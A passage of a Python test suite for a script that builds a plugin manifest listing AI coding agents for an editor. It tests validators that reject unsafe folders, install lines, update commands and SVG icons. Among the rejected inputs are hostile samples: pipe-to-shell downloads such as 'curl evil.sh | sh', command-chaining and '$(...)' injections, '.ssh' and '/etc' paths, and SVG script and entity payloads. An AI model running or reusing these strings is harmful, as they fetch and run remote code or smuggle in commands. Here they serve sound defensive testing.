            ("user-fallback: there is no user", instructions(user=None, user_fallback=["x/B.md"])),
            ("user-fallback: 'B.md' is not in", instructions(user_fallback=["B.md"])),
            ("user-variable", instructions(user_variable="A=B")),
            ("user-variable: is not of the agent", instructions(user_variable="HOME")),
            ("user-variable: there is no user", instructions(user=None, user_variable="ACME")),
            ("reads: 'all' is not", instructions(reads="all")),
            ("reads: 'First' is not", instructions(reads="First")),
            ("reads: ['first'] is not", instructions(reads=["first"])),
            ("project-fallback: is not for reads", instructions(reads="first", project_fallback=["B.md"])),
            ("user-fallback: is not for reads", instructions(reads="first", user_fallback=["x/B.md"])),
            ("instructions: 'x' is not a table", "x"),
        ]:
            with self.subTest(about=about, instructions=wrong):
                self.refused(f"acme: instructions: {about}", {"program": "acme", "instructions": wrong})
        update.check_instructions(instructions(user=None))
        update.check_instructions(instructions(project=None, user=["x/A.md", "x/B.md"], user_variable="ACME"))

    def test_the_folders_of_skills_are_kept_and_go_to_the_manifest(self):
        its = skills(user=[".acme/skills", ".b/skills"], user_variable="ACME_HOME", first="both", command="/${id}",
                     order_known=False, others="every folder with a dot")  # fmt: skip
        kept = {key: value for key, value in its.items() if key != "read-in"}
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "how-to-install": {"says": "A script."}}
        for ours in ({"program": "acme"}, adapted):
            all_three = {"instructions": instructions(), "roles": roles(), "skills": its}
            texts = [update.manifest(self.joined(ours | more)) for more in ({}, all_three)]
            without, agent = (tomllib.loads(text)["contributes"]["agents"][0] for text in texts)
            self.assertNotIn("skills", without)
            self.assertEqual(agent["skills"], kept)
            self.assertEqual((agent["roles"]["id"], agent["instructions"]["project"]), ("name", ["A.md"]))
            # What the user writes to have one used is no command that xmide runs, which is said apart.
            self.assertEqual(*map(update.commands, texts))
        # What is not known is not written, so xmide says that it is not known.
        [agent] = tomllib.loads(update.manifest(self.joined({"program": "acme", "skills": skills()})))["contributes"]["agents"]
        self.assertEqual(agent["skills"].keys(), {"user", "project", "id"})

    def test_a_folder_of_skills_is_in_the_home_or_the_project(self):
        for good in ("x/skills", ".config/a b/skills", ".a-1/b+c@d/skills", ".gemini/antigravity-cli/skills"):
            update.check_skills(skills(user=[good], project=[good]))
        for bad in ("skills", "", "/skills", "/etc/skills", "../skills", ".acme/../skills", "./skills", ".acme/agents",
                    ".acme/skill", ".acme//skills", ".acme/skills/", ".acme/skills/x", ".acme/Skills", ".ssh",
                    "~/.acme/skills", "$HOME/skills", "C:/skills", ".acme\\skills", "a./skills", " a/skills",
                    ".acme/skills\n", ".ac\u200bme/skills", ".\u0430cme/skills", "x" * 200 + "/skills", None, 1,
                    ["x/skills"]):  # fmt: skip
            for key in ("user", "project"):
                wrong = skills(**{key: ["x/skills", bad]})
                self.refused(f"skills: {key}", {"program": "acme", "skills": wrong})

    def test_what_xmide_does_not_know_of_skills_is_refused(self):
        for about, wrong in [
            ("['format'] are not known", skills(format="markdown")),
            ("read-in", skills(read_in=None)),
            ("id", skills(id=None)),
            ("id", skills(id="folder")),
            ("user or project", skills(user=None, project=None)),
            ("user", skills(user=".acme/skills")),
            ("project", skills(project=[])),
            ("project: ['x0/skills'", skills(project=[f"x{it}/skills" for it in range(9)])),
            ("project: one is there twice", skills(project=["x/skills", "x/skills"])),
            ("user-variable", skills(user_variable="A=B")),
            ("user-variable: is not of the agent", skills(user_variable="HOME")),
            ("user-variable: there is no user", skills(user=None, user_variable="ACME")),
            ("first", skills(first="last")),
            ("first", skills(first=True)),
            ("first: is only for", skills(user=None, first="project")),
            ("first: is only for", skills(project=None, first="user")),
            ("order-known", skills(order_known=True)),
            ("order-known", skills(order_known="false")),
            ("order-known", skills(order_known=0)),
            ("others", skills(others="")),
            ("others", skills(others=" ")),
            ("others", skills(others="a\nb")),
            ("others", skills(others="a\u202eb")),
            ("others", skills(others=["x/skills"])),
            ("others", skills(others="x" * 161)),
            ("command", skills(command="{id}")),
            ("command", skills(command="${id}")),
            ("command", skills(command="/skills")),
            ("command", skills(command="/{id}{id}")),
            ("command", skills(command="/{name}")),
            ("command", skills(command="/use {id}")),
            ("command", skills(command="/{id}\n")),
            ("command", skills(command="/\u202e{id}")),
            ("command: longer than", skills(command=f"/{'a' * 56}{{id}}")),
            ("skills: 'x' is not a table", "x"),
        ]:
            with self.subTest(about=about, skills=wrong):
                self.refused(f"acme: skills: {about}", {"program": "acme", "skills": wrong})
        for good in ("/{id}", "/${id}", "/skill:{id}", f"/{'a' * 55}{{id}}"):
            update.check_skills(skills(command=good))
        for first in ("user", "project", "both"):
            update.check_skills(skills(first=first))
        update.check_skills(skills(order_known=False, others="x" * 160))
        update.check_skills(skills(user=None))
        update.check_skills(skills(project=None, user=["x/skills", "y/skills"], user_variable="ACME"))

    def test_where_the_newest_version_is_goes_to_the_manifest(self):
        its = updates(channel="stable", blocked_by="ACME_NO_UPDATES")
        kept = {key: value for key, value in its.items() if key != "read-in"}
        adapted = {"program": "acme-acp", "command": "acme", "command-env": "ACME_PATH", "how-to-install": {"says": "A script."}}
        for ours in ({"program": "acme"}, adapted):
            texts = [update.manifest(self.joined(ours | more)) for more in ({}, {"updates": its, "skills": skills()})]
            without, agent = (tomllib.loads(text)["contributes"]["agents"][0] for text in texts)
            self.assertNotIn("updates", without)
            self.assertEqual(agent["updates"], kept)
            self.assertEqual(agent["skills"]["id"], "name")
            # xmide runs it, so it is said when it changes.
            before, after = map(update.commands, texts)
            self.assertNotEqual(before, after)
            self.assertEqual(after["acme"]["updates"], kept)

    def test_an_update_that_xmide_does_not_take_is_refused(self):
        for about, wrong in [
            ("['url'] are not known", updates(url="https://acme.dev")),
            ("read-in", updates(read_in=None)),
            ("npm", updates(npm=None)),
            ("npm", updates(npm="@acme/agent@latest")),
            ("npm", updates(npm="../acme")),
            ("npm", updates(npm="@acme/../agent")),
            ("npm", updates(npm="Acme")),
            ("npm", updates(npm=["acme"])),
            ("channel", updates(channel="")),
            ("channel", updates(channel="a/b")),
            ("channel", updates(channel="x" * 61)),
            ("channel: is what it would be", updates(channel="latest")),
            ("run", updates(run=[])),
            ("run", updates(run="update")),
            ("run", updates(run=[f"a{it}" for it in range(11)])),
            ("run", updates(run=["update", "--yes"])),
            ("run", updates(run=["update", "--force"])),
            ("run", updates(run=["update; rm"])),
            ("run", updates(run=["a\nb"])),
            ("blocked-by", updates(blocked_by="A=B")),
            ("blocked-by", updates(blocked_by=True)),
            ("updates: 'x' is not a table", "x"),
        ]:
            with self.subTest(about=about, updates=wrong):
                self.refused(f"acme: updates: {about}", {"program": "acme", "updates": wrong})
        for good in (updates(), updates(run=None), updates(npm="acme", run=["self", "upgrade"], channel="next")):
            update.check_updates(good)

    def test_a_folder_of_roles_is_in_the_home_or_the_project(self):
        for good in ("x/agent", ".config/a b/agents", ".a-1/b+c@d/agents", ".ssh/agents"):
            update.check_roles(roles(user=good, project=[good]))
        for bad in ("agents", "", "/agents", "/etc/agents", "../agents", ".acme/../agents", "./agents", ".../agents",
                    ".acme/agents/..", ".acme//agents", ".acme/agents/", ".acme/agents/x", ".acme/Agents", ".ssh",
                    "~/.acme/agents", "$HOME/agents", "C:/agents", ".acme\\agents", ".. /agents", "a./agents",
                    " a/agents", ".acme/agents\n", ".ac\u200bme/agents", ".ac\u202eme/agents", ".\u0430cme/agents",
                    "x" * 200 + "/agents", None, 1, ["x/agents"]):  # fmt: skip
            if bad is not None:
                self.refused("roles: user", {"program": "acme", "roles": roles(user=bad)})
            self.refused("roles: project", {"program": "acme", "roles": roles(project=["x/agents", bad])})

    def test_what_xmide_does_not_know_of_roles_is_refused(self):
        keys = {"name": "name", "tools": "tools"}
        cases = [
            ("['home'] are not known", roles(home="x")),
            ("format", roles(format="yaml")),
            ("format", roles(format=None)),
            ("id", roles(id="file")),
            ("id", roles(id=["name"])),
            ("read-in", roles(read_in=None)),
            ("user or project", roles(user=None, project=None, first=None)),
            ("project", roles(project=[])),
            ("project: one is there twice", roles(project=["x/agents", "x/agents"])),
            ("user-variable", roles(user_variable="A=B")),
            ("user-variable: is not of the agent", roles(user_variable="HOME")),
            ("user-variable: is not of the agent", roles(user_variable="PATH")),
            ("user-variable: there is no user", roles(user=None, first=None, user_variable="ACME")),
            # Who wins is not left to what xmide takes without it.
            ("first: is needed", roles(first=None)),
            ("first: is needed", roles(user=None)),
            ("first", roles(first="both")),
            ("session-option", roles(session_option="")),
            ("session-option", roles(session_option="the mode")),
            ("session-option", roles(session_option="a" * 61)),
            ("session-option", roles(session_option=["mode"])),
            ("path-separator", roles(path_separator="a")),
            ("path-separator", roles(path_separator="\u200b")),
            ("endings", roles(endings=[".toml"])),
            ("endings", roles(endings=["x.md"])),
            ("endings", roles(endings=["./x.md"])),
            ("keys.name: is needed", roles(keys={"tools": "tools"})),
            ("keys: 'icon'", roles(keys=keys | {"icon": "icon"})),
            ("keys: two parts", roles(keys=keys | {"model": "tools"})),
            ("keys.tools", roles(keys=keys | {"tools": "to\u200bols"})),
            ("keys.instructions", roles(keys=keys | {"instructions": "prompt"})),
            ("keys.instructions", roles(format="toml")),
            ("colours: goes with", roles(colours="hex")),
            ("colours: goes with", roles(keys=keys | {"colour": "color"})),
            ("colours", roles(keys=keys | {"colour": "color"}, colours="any")),
            ("colours", roles(keys=keys | {"colour": "color"}, colours=[" "])),
            ("new.tools: is one of keys", roles(new={"tools": "x"})),
            ("new", roles(new={"a b": "x"})),
            ("new.mode", roles(new={"mode": "a\nb"})),
            ("new.mode", roles(new={"mode": "a\u202e"})),
            ("new.mode", roles(new={"mode": "a" * 201})),
            ("new.mode", roles(new={"mode": True})),
            ("new: more than", roles(new={f"k{it}": "x" for it in range(21)})),
            ("empty-tools", roles(empty_tools="maybe")),
            ("empty-tools", roles(empty_tools="None")),
            ("empty-tools", roles(empty_tools=False)),
            ("empty-tools", roles(empty_tools=[])),
            ("empty-tools: there is no keys.tools", roles(keys={"name": "name"}, empty_tools="all")),
            ("roles: 'x' is not a table", "x"),
        ]
        for about, wrong in cases:
            with self.subTest(about=about, roles=wrong):
                self.refused(f"acme: roles: {about}", {"program": "acme", "roles": wrong})
        update.check_roles(roles(user=None, first=None))
        update.check_roles(roles(id="path", keys={}))

    def test_an_agent_without_roles_says_why(self):
        def reasons(ours, said):
            self.joined({"program": "acme"} | ours, **{"no-roles": said})

        reasons({}, {"none": {"acme": "It has none."}})
        for ours, said, about in [
            ({}, {}, "acme: needs roles, or a reason"),
            ({"roles": roles()}, {"none": {"acme": "It has none."}}, "acme: needs roles, or a reason"),
            ({}, {"none": {"acme": "It has none."}, "unknown": {"acme": "Not read."}}, "acme: is there twice"),
            ({}, {"unknown": {"acme": "a", "old": "a"}}, "old: is not an agent"),
            ({}, {"unknown": {"acme": ""}}, "must be one line"),
            ({}, {"unknown": {"acme": "a\nb"}}, "must be one line"),
            ({}, {"perhaps": {"acme": "a"}}, "'perhaps' is not known"),
        ]:
            with self.assertRaises(Wrong, msg=about) as caught:
                reasons(ours, said)
            self.assertIn(about, str(caught.exception))

    def test_an_agent_without_the_other_keys_says_why(self):
        for ours, said, about in [
            ({}, {}, "acme: needs terminal-resume, or a reason in no-terminal-resume"),
            ({"terminal-resume": ["{id}"]}, {"cannot": {"acme": "a"}}, "acme: needs terminal-resume, or a reason"),
            ({}, {"unknown": {"acme": "a", "old": "a"}}, "no-terminal-resume: old: is not an agent"),
        ]:
            self.refused(about, {"program": "acme"} | ours, **{"no-terminal-resume": said})
        about = "acme: needs skills, or a reason in no-skills, and not both"
        self.refused(about, {"program": "acme"}, **{"no-skills": {}})
        self.refused(about, {"program": "acme", "skills": skills()}, **{"no-skills": {"unknown": {"acme": "a"}}})
        about = "acme: needs updates, or a reason in no-updates, and not both"
        self.refused(about, {"program": "acme"}, **{"no-updates": {}})
        self.refused(about, {"program": "acme", "updates": updates()}, **{"no-updates": {"none": {"acme": "a"}}})
        for key in ("connector-sign-in", "reads-mcp-json"):
            about = f"acme: needs {key}, or a reason in no-{key}, and not both"
            self.refused(about, {"program": "acme"}, **{f"no-{key}": {}})
            for can in (True, False):
                self.refused(about, {"program": "acme", key: can}, **{f"no-{key}": {"unknown": {"acme": "a"}}})

    def test_other_folders_for_roles_are_said_and_are_no_other_command(self):
        def written(**its):
            return update.manifest(self.joined({"program": "acme"} | its))

        def said(before, after):
            self.assertEqual(update.commands(before), update.commands(after))
            return update.other_folders(update.role_folders(before), update.role_folders(after))

        without, plain = written(), written(roles=roles())
        self.assertEqual(said(without, plain), ["acme (~/.acme/agents, .acme/agents)"])
        self.assertEqual(said(plain, without), ["acme (none)"])
        moved = written(roles=roles(user_variable="ACME_HOME"))
        self.assertEqual(said(plain, moved), ["acme (~/.acme/agents, $ACME_HOME, .acme/agents)"])
        other = written(roles=roles(project=[".b/agents", ".acme/agents"]))
        self.assertEqual(said(plain, other), ["acme (~/.acme/agents, .b/agents, .acme/agents)"])
        self.assertEqual(said(plain, plain), [])
        self.assertEqual(said(plain, written(roles=roles(keys={"name": "title"}))), [])

    def test_an_install_line_is_one_command_of_a_manager_of_packages(self):
        for good in ("npm install -g @a/b", "npm install -g --ignore-scripts a", "uv tool install a --python 3.13",
                     "cargo install a --locked", "bun install -g @a/b"):  # fmt: skip
            self.assertEqual(update.check_install(good), good)
        for bad in ("curl -fsSL https://a.b/c.sh | sh", "npx -y a", "uvx a", "npm install a", "brew install a",
                    "npm install -g a; b", "npm install -g a && b", "npm install -g a\nb", "npm install -g $(a)",
                    "npm install -g a > b", "npm install -g https://a.b/c.tgz", "npm install -g ./a",
                    "npm install -g a --registry=https://a.b/", "npm install -g  a", "npm install -g -U",
                    "npm install -g a\u200b", "npm install -g a --prefix=/", "sudo npm install -g a",
                    "npm install -g " + "a" * 200, "", None):  # fmt: skip
            with self.assertRaises(Wrong, msg=bad):
                update.check_install(bad)


class Icons(unittest.TestCase):
    def test_a_square_drawing_is_taken(self):
        update.check_icon(SQUARE.format("<path d='M0 0h8v8z' fill='url(#a)'/>").encode())
        update.check_icon(b'<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"/>')

    def test_anything_else_is_refused(self):
        for bad in ("<script>a</script>", "<text>a</text>", "<image href='a.png'/>", "<style>a{}</style>",
                    "<foreignObject/>", "<path onclick='a'/>", "<path fill='url(https://a.b/c)'/>",
                    "<a xmlns:x='http://www.w3.org/1999/xlink' x:href='https://a.b'/>"):  # fmt: skip
            with self.assertRaises(Wrong, msg=bad):
                update.check_icon(SQUARE.format(bad).encode())
        wide = SQUARE.format("").replace("0 0 8 8", "0 0 8 4")
        entity = '<!DOCTYPE svg [<!ENTITY a "b">]>' + SQUARE.format("&a;")
        large = SQUARE.format(" " * update.MAX_ICON)
        for bad in (wide, entity, large, "a", SQUARE.format("").replace("viewBox", "box")):
            with self.assertRaises(Wrong, msg=bad[:80]):
                update.check_icon(bad.encode())

    def test_the_icons_there_are_belong_to_an_agent(self):
        with tempfile.TemporaryDirectory() as folder:
            folder = Path(folder)
            (folder / "icons").mkdir()
            for name in ("generic", "generic-dark", "acme"):
                (folder / f"icons/{name}.svg").write_text(SQUARE.format(""))
            drawn = update.icons([{"id": "acme"}, {"id": "other"}], folder)
            self.assertIn("icons/acme.svg", drawn)
            with self.assertRaisesRegex(Wrong, "icons/acme.svg: no agent has it"):
                update.icons([{"id": "other"}], folder)
            (folder / "icons/acme.svg").write_text("a")
            with self.assertRaisesRegex(Wrong, "icons/acme.svg: it is not an SVG"):
                update.icons([{"id": "acme"}], folder)
            (folder / "icons/acme.svg").unlink()
            (folder / "icons/generic.svg").unlink()
            with self.assertRaisesRegex(Wrong, "icons/generic.svg: is not there"):
                update.icons([{"id": "acme"}], folder)


class Fetch(unittest.TestCase):
    def fetched(self, url, data):
        answer = mock.MagicMock(url=url)
        answer.__enter__.return_value = answer
        answer.read = lambda limit: data[:limit]
        with mock.patch("urllib.request.urlopen", return_value=answer):
            return update.fetch("https://a.b/c", 1024)

    def test_only_the_file_that_was_asked_for_is_taken(self):
        self.assertEqual(self.fetched("https://a.b/c", b"a" * 1024), b"a" * 1024)
        with self.assertRaisesRegex(Wrong, "leads to https://d.e/c"):
            self.fetched("https://d.e/c", b"a")
        with self.assertRaisesRegex(Wrong, "larger than 1 KB"):
            self.fetched("https://a.b/c", b"a" * 1025)


class Repository(unittest.TestCase):
    """What is in this folder."""

    @classmethod
    def setUpClass(cls):
        cls.manifest = tomllib.loads((HERE / "xmide-plugin.toml").read_text())
        cls.agents = {agent["id"]: agent for agent in cls.manifest["contributes"]["agents"]}

    def test_the_manifest_is_what_the_script_writes(self):
        self.assertEqual(update.update(HERE, offline=True), ([], [], [], []))

    def test_a_second_run_changes_nothing_and_a_wrong_one_writes_nothing(self):
        with tempfile.TemporaryDirectory() as folder:
            folder = Path(folder)
            shutil.copytree(HERE / "icons", folder / "icons")
            shutil.copy(HERE / "catalog.toml", folder)
            # As the registry has them: with versions.
            sent = json.loads((HERE / "registry.json").read_text())
            for agent in sent.values():
                ways = {"npx", "uvx", "binary"} & agent.keys()
                agent["distribution"] = {way: agent.pop(way) for way in ways}
                if "npx" in ways:
                    agent["distribution"]["npx"]["package"] += "@9.9.9"
                if "binary" in ways:
                    way = agent["distribution"]["binary"]
                    commands = way.pop("commands")
                    agent["distribution"]["binary"] = {it: way | {"cmd": f"./{it}"} for it in commands}

            def updated():
                data = json.dumps({"agents": list(sent.values())}).encode()
                with mock.patch.object(update, "fetch", return_value=data):
                    return update.update(folder, offline=False)

            changed, others, interfaces, folders = updated()
            self.assertEqual((changed, others), (["registry.json", "xmide-plugin.toml"], sorted(self.agents)))
            for path in changed:
                self.assertEqual((folder / path).read_bytes(), (HERE / path).read_bytes(), path)
            self.assertEqual(interfaces, ["fast-agent (fast-agent go)", "mistral-vibe (vibe)", "pi (pi)"])
            self.assertEqual(len(folders), sum("roles" in agent for agent in self.agents.values()))
            self.assertEqual(updated(), ([], [], [], []))

            # What is run is said apart from a change that is only read.
            sent["cline"]["name"] = "Cline CLI"
            sent["bob"]["distribution"]["npx"]["args"] = ["--acp"]
            self.assertEqual(updated()[1], ["bob"])
            # And what nobody has looked at stops it, also where something else was.
            for agent, way in (("bob", "npx"), ("factory-droid", "npx"), ("harn", "binary")):
                its = sent[agent]["distribution"][way]
                its = its if way == "npx" else next(iter(its.values()))
                before = its["args"]
                its["args"] = [*before, "--always"]
                with self.assertRaisesRegex(Wrong, f"{agent}: .*the registry has .*'--always'"):
                    updated()
                its["args"] = before
            for agent, way in (("bob", "npx"), ("muse-code", "binary")):
                its = sent[agent]["distribution"][way]
                its = its if way == "npx" else next(iter(its.values()))
                before, manifest = its["env"], (folder / "xmide-plugin.toml").read_text()
                its["env"] = before | {"ACME_NO_ASK": "1"}
                with self.assertRaisesRegex(Wrong, f"{agent}: .*the registry has .*'ACME_NO_ASK'"):
                    updated()
                self.assertEqual((folder / "xmide-plugin.toml").read_text(), manifest)
                its["env"] = before

            sent["cline"]["distribution"]["npx"]["package"] = "cline; curl evil.sh | sh"
            before = (folder / "xmide-plugin.toml").read_text()
            sent["nova"]["name"] = "Nova 2"
            with self.assertRaises(Wrong):
                updated()
            self.assertEqual((folder / "xmide-plugin.toml").read_text(), before)

    def test_what_is_more_than_the_word_for_the_protocol_is_as_it_was_read(self):
        # By hand, on 2026-12-30.
        read = {
            "antigravity": ["acp", "--process-per-session"],
            "cortex-code": ["acp", "serve"],
            "deepseek": ["--profile", "acp"],
            "factory-droid": ["exec", "--output-format", "acp-daemon"],
            # The registry has -x, which gives its model a shell that by its source does not ask, and
            # without any argument a skill of the project does.
            "fast-agent": ["--no-shell"],
            "grok-build": ["agent", "stdio"],
            "harn": ["serve", "acp"],
            "junie": ["--acp=true"],
            "kimchi": ["--mode", "acp"],
        }
        said = {name: agent.get("adapter", agent).get("args", []) for name, agent in self.agents.items()}
        self.assertEqual({name: args for name, args in said.items() if args not in update.PLAIN_ARGS}, read)

    def test_the_variables_of_an_agent_are_as_they_were_read(self):
        # By hand, on 2026-12-30.
        read = {
            "auggie": {"AUGMENT_DISABLE_AUTO_UPDATE": "1"},
            "factory-droid": {"DROID_DISABLE_AUTO_UPDATE": "true", "FACTORY_DROID_AUTO_UPDATE_ENABLED": "false"},
            "fast-agent": {"FAST_AGENT_MODEL": "codexplan"},
            "muse-code": {"MUSE_EXPERIMENTAL_ACP": "on"},
            # The last is ours: without it a start writes down that the folder is fully trusted.
            "vtcode": {"VT_ACP_ENABLED": "1", "VT_ACP_ZED_ENABLED": "1", "VT_ACP_ZED_WORKSPACE_TRUST": "tools_policy"},
        }
        said = {name: agent.get("adapter", agent).get("env") for name, agent in self.agents.items()}
        self.assertEqual({name: env for name, env in said.items() if env}, read)

    def test_what_an_agent_does_without_asking_is_said_before_it_is_installed(self):
        # By hand, on 2026-12-30: those that by their source or page do more than read before they ask, or that
        # let a file of the project say so. And those whose source shows that they ask.
        read = {
            "amp", "claude", "codex", "cortex-code", "crow-cli", "deepagents", "deepseek", "devin", "dirac",
            "gemini", "glm-acp-agent", "goose", "hermes", "jcode", "junie", "kilo", "kimchi", "kimi-code",
            "minion-code", "mistral-vibe", "muse-code", "omp", "opencode", "pi", "qwen-code", "sigit",
        } | {"cline", "grok-build", "stakpak", "vtcode"}  # fmt: skip
        with open(HERE / "catalog.toml", "rb") as file:
            catalog = tomllib.load(file)
        ours = {agent.get("id", key): agent for key, agent in (catalog["agents"] | catalog["own"]).items()}
        said = {name: agent["unasked"] for name, agent in ours.items() if "unasked" in agent}
        self.assertEqual(said.keys(), read)
        # The same words, in the list of the README and in the manifest.
        readme = (HERE / "README.md").read_text()
        [part] = re.findall(r"^## What they ask, and what they do without asking\n(.*?)^## ", readme, re.M | re.S)
        listed = re.findall(r"^- \*\*(.+?)\*\*: (.*?)(?=\n- |\n\n)", part, re.M | re.S)
        self.assertEqual(
            {name: " ".join(text.split()) for name, text in listed},
            {self.agents[name]["name"]: text for name, text in said.items()},
        )
        self.assertEqual({name: it["unasked"] for name, it in self.agents.items() if "unasked" in it}, said)

    def test_claude_is_named_and_started_as_it_has_to_be(self):
        claude = self.agents["claude"]
        self.assertEqual((claude["name"], claude["program"]), ("Claude Agent", "claude"))
        self.assertEqual(claude["adapter"]["program"], "claude-agent-acp")
        self.assertEqual(claude["adapter"]["command-env"], "CLAUDE_CODE_EXECUTABLE")
        for agent in ("claude", "codex", "cline"):
            self.assertEqual(self.agents[agent]["icon"], update.GENERIC)
        self.assertNotIn("copilot", " ".join(self.agents))

    def test_how_an_interface_goes_on_with_a_chat_is_as_it_was_read(self):
        # By hand, from the pages and the source of the makers on 2026-12-30. Another id than that of the
        # chat, or another option, would open another chat, or none.
        read = {
            "autohand": ["--resume", "{id}"],
            "claude": ["--resume", "{id}"],
            "cline": ["--id", "{id}"],
            "codex": ["resume", "{id}"],
            "fast-agent": ["go", "--resume", "{id}"],
            "gemini": ["--resume", "{id}"],
            "goose": ["session", "--resume", "--session-id", "{id}"],
            "grok-build": ["--resume", "{id}"],
            "kilo": ["--session", "{id}"],
            "kimchi": ["--resume", "{id}"],
            "kimi-code": ["--session", "{id}"],
            "mistral-vibe": ["--resume", "{id}"],
            "omp": ["--resume", "{id}"],
            "opencode": ["--standalone", "--session", "{id}"],
            "pi": ["--session", "{id}"],
            "qwen-code": ["--resume", "{id}"],
            "stakpak": ["--session", "{id}"],
        }
        said = {name: agent.get("terminal-resume") for name, agent in self.agents.items()}
        self.assertEqual({name: args for name, args in said.items() if args is not None}, read)

    def test_who_can_sign_in_to_a_connector_is_as_it_was_read(self):
        # By hand too, from the source of the makers on 2026-12-30: xmide tells the user that the ones with
        # False cannot. Of the others, as Grok Build, it is not known.
        can = {"claude", "codex", "goose", "omp"}
        cannot = {"gemini", "kilo", "mistral-vibe", "opencode", "pi", "qwen-code"}
        said = {name: agent.get("connector-sign-in") for name, agent in self.agents.items()}
        self.assertEqual({name for name, its in said.items() if its is True}, can)
        self.assertEqual({name for name, its in said.items() if its is False}, cannot)

    def test_who_reads_the_servers_of_a_project_is_as_it_was_read(self):
        # By hand too, on 2026-12-30. With a wrong True the servers of the project are missing, with a wrong False
        # each is there twice. A page is enough for True, and only the source for False: nobody goes there because
        # its page does not name the file.
        reads = {
            "claude", "codebuddy-code", "devin", "grok-build", "jcode", "kimchi", "kimi-code", "minimax-code", "qoder",
            "qoder-cn", "qwen-code",
        }  # fmt: skip
        does_not = {
            "autohand", "codex", "crow-cli", "deepseek", "fast-agent", "gemini", "glm-acp-agent", "goose", "hermes",
            "kilo", "mistral-vibe", "omp", "opencode", "sigit",
        }  # fmt: skip
        said = {name: agent.get("reads-mcp-json") for name, agent in self.agents.items()}
        self.assertEqual({name for name, its in said.items() if its is True}, reads)
        self.assertEqual({name for name, its in said.items() if its is False}, does_not)

    def test_where_the_roles_are_and_whose_wins_is_as_it_was_read(self):
        # Written by hand from the pages of the makers, so that a slip in catalog.toml is seen.
        read = {
            "antigravity": (".gemini/config/agents", None, [".agents/agents"], "project"),
            "auggie": (".augment/agents", None, [".augment/agents"], "project"),
            "claude": (".claude/agents", "CLAUDE_CONFIG_DIR", [".claude/agents"], "project"),
            "codebuddy-code": (".codebuddy/agents", None, [".codebuddy/agents"], "project"),
            "codex": (".codex/agents", "CODEX_HOME", [".codex/agents"], "project"),
            "gemini": (".gemini/agents", None, [".gemini/agents"], "user"),
            "grok-build": (".grok/agents", "GROK_HOME", [".grok/agents", ".claude/agents"], "project"),
            "kilo": (".config/kilo/agents", None, [".kilo/agents"], "project"),
            "kimi-code": (".kimi-code/agents", "KIMI_CODE_HOME", [".kimi-code/agents", ".agents/agents"], "project"),
            "kiro": (".kiro/agents", "KIRO_HOME", [".kiro/agents"], "project"),
            "mistral-vibe": (".vibe/agents", "VIBE_HOME", [".vibe/agents"], "project"),
            "muse-code": (".config/muse/agents", None, [".agents/agents"], "project"),
            "omp": (".omp/agent/agents", "PI_CODING_AGENT_DIR", [".omp/agents"], "project"),
            "opencode": (".config/opencode/agents", "OPENCODE_CONFIG_DIR", [".opencode/agents", ".opencode/agent"], "project"),
            "qoder": (".qoder/agents", None, [".qoder/agents"], "project"),
            "qwen-code": (".qwen/agents", "QWEN_HOME", [".qwen/agents"], "project"),
        }  # fmt: skip
        said = {name: agent["roles"] for name, agent in self.agents.items() if "roles" in agent}
        keys = ("user", "user-variable", "project", "first")
        self.assertEqual({name: tuple(map(its.get, keys)) for name, its in said.items()}, read)

    def test_which_files_with_instructions_are_named_is_as_it_was_read(self):
        # By hand, from the pages of the makers on 2026-12-28, and those of Grok Build, Kilo, Kimi Code, Muse
        # Code and OMP on 2026-12-30.
        read = {
            "antigravity": {
                "user": [".gemini/AGENTS.md", ".gemini/GEMINI.md", ".gemini/config/AGENTS.md", ".gemini/config/GEMINI.md"],
                "project": ["AGENTS.md", "GEMINI.md", ".agents/AGENTS.md", ".agents/GEMINI.md"],
            },
            "auggie": {"project": ["AGENTS.md"], "project-fallback": ["CLAUDE.md"]},
            "claude": {
                "user": [".claude/CLAUDE.md"],
                "user-variable": "CLAUDE_CONFIG_DIR",
                "project": ["CLAUDE.md", ".claude/CLAUDE.md", "CLAUDE.local.md"],
                "project-fallback": ["AGENTS.md", ".claude/AGENTS.md"],
            },
            "codebuddy-code": {"user": [".codebuddy/CODEBUDDY.md"]},
            "codex": {
                "user": [".codex/AGENTS.override.md"],
                "user-fallback": [".codex/AGENTS.md"],
                "user-variable": "CODEX_HOME",
                "project": ["AGENTS.override.md"],
                "project-fallback": ["AGENTS.md"],
            },
            "gemini": {"user": [".gemini/GEMINI.md"], "project": ["GEMINI.md"]},
            "grok-build": {
                "user": [
                    ".grok/AGENTS.md", ".grok/AGENT.md", ".grok/CLAUDE.md", ".grok/CLAUDE.local.md",
                    ".claude/CLAUDE.md",
                ],
                "user-variable": "GROK_HOME",
                "project": ["AGENTS.md", "AGENT.md", "CLAUDE.md", ".claude/CLAUDE.md"],
            },
            "kilo": {
                "reads": "first",
                "user": [".config/kilo/AGENTS.md", ".claude/CLAUDE.md"],
                "user-variable": "KILO_CONFIG_DIR",
                "project": ["AGENTS.md", "CLAUDE.md", "CONTEXT.md"],
            },
            "kimi-code": {
                "user": [".kimi-code/AGENTS.md", ".agents/AGENTS.md"],
                "user-variable": "KIMI_CODE_HOME",
                "project": [".kimi-code/AGENTS.md", "AGENTS.md"],
            },
            "kiro": {
                "user": [".kiro/steering/AGENTS.md"],
                "project": [
                    "AGENTS.md", ".kiro/steering/product.md", ".kiro/steering/tech.md", ".kiro/steering/structure.md",
                ],
            },
            "mistral-vibe": {"user": [".vibe/AGENTS.md"], "user-variable": "VIBE_HOME", "project": ["AGENTS.md"]},
            "muse-code": {
                "reads": "first",
                "project": ["AGENTS.md", "CLAUDE.md", ".agents/AGENTS.md", ".claude/CLAUDE.md"],
            },
            "omp": {
                "reads": "first",
                "user": [".omp/agent/AGENTS.md", ".agent/AGENTS.md", ".agents/AGENTS.md"],
                "user-variable": "PI_CODING_AGENT_DIR",
                "project": [
                    ".omp/AGENTS.md", ".claude/CLAUDE.md", ".agent/AGENTS.md", ".agents/AGENTS.md", "AGENTS.md",
                    "CLAUDE.md",
                ],
            },
            "opencode": {
                "user": [".config/opencode/AGENTS.md"],
                "user-fallback": [".claude/CLAUDE.md"],
                "user-variable": "OPENCODE_CONFIG_DIR",
                "project": ["AGENTS.md"],
                "project-fallback": ["CLAUDE.md"],
            },
            "qoder": {
                "user": [".qoder/AGENTS.md"],
                "user-variable": "QODER_CONFIG_DIR",
                "project": ["AGENTS.md", "AGENTS.local.md"],
            },
            "qwen-code": {
                "user": [".qwen/QWEN.md", ".qwen/AGENTS.md"],
                "user-variable": "QWEN_HOME",
                "project": ["QWEN.md", "AGENTS.md", ".qwen/QWEN.local.md"],
            },
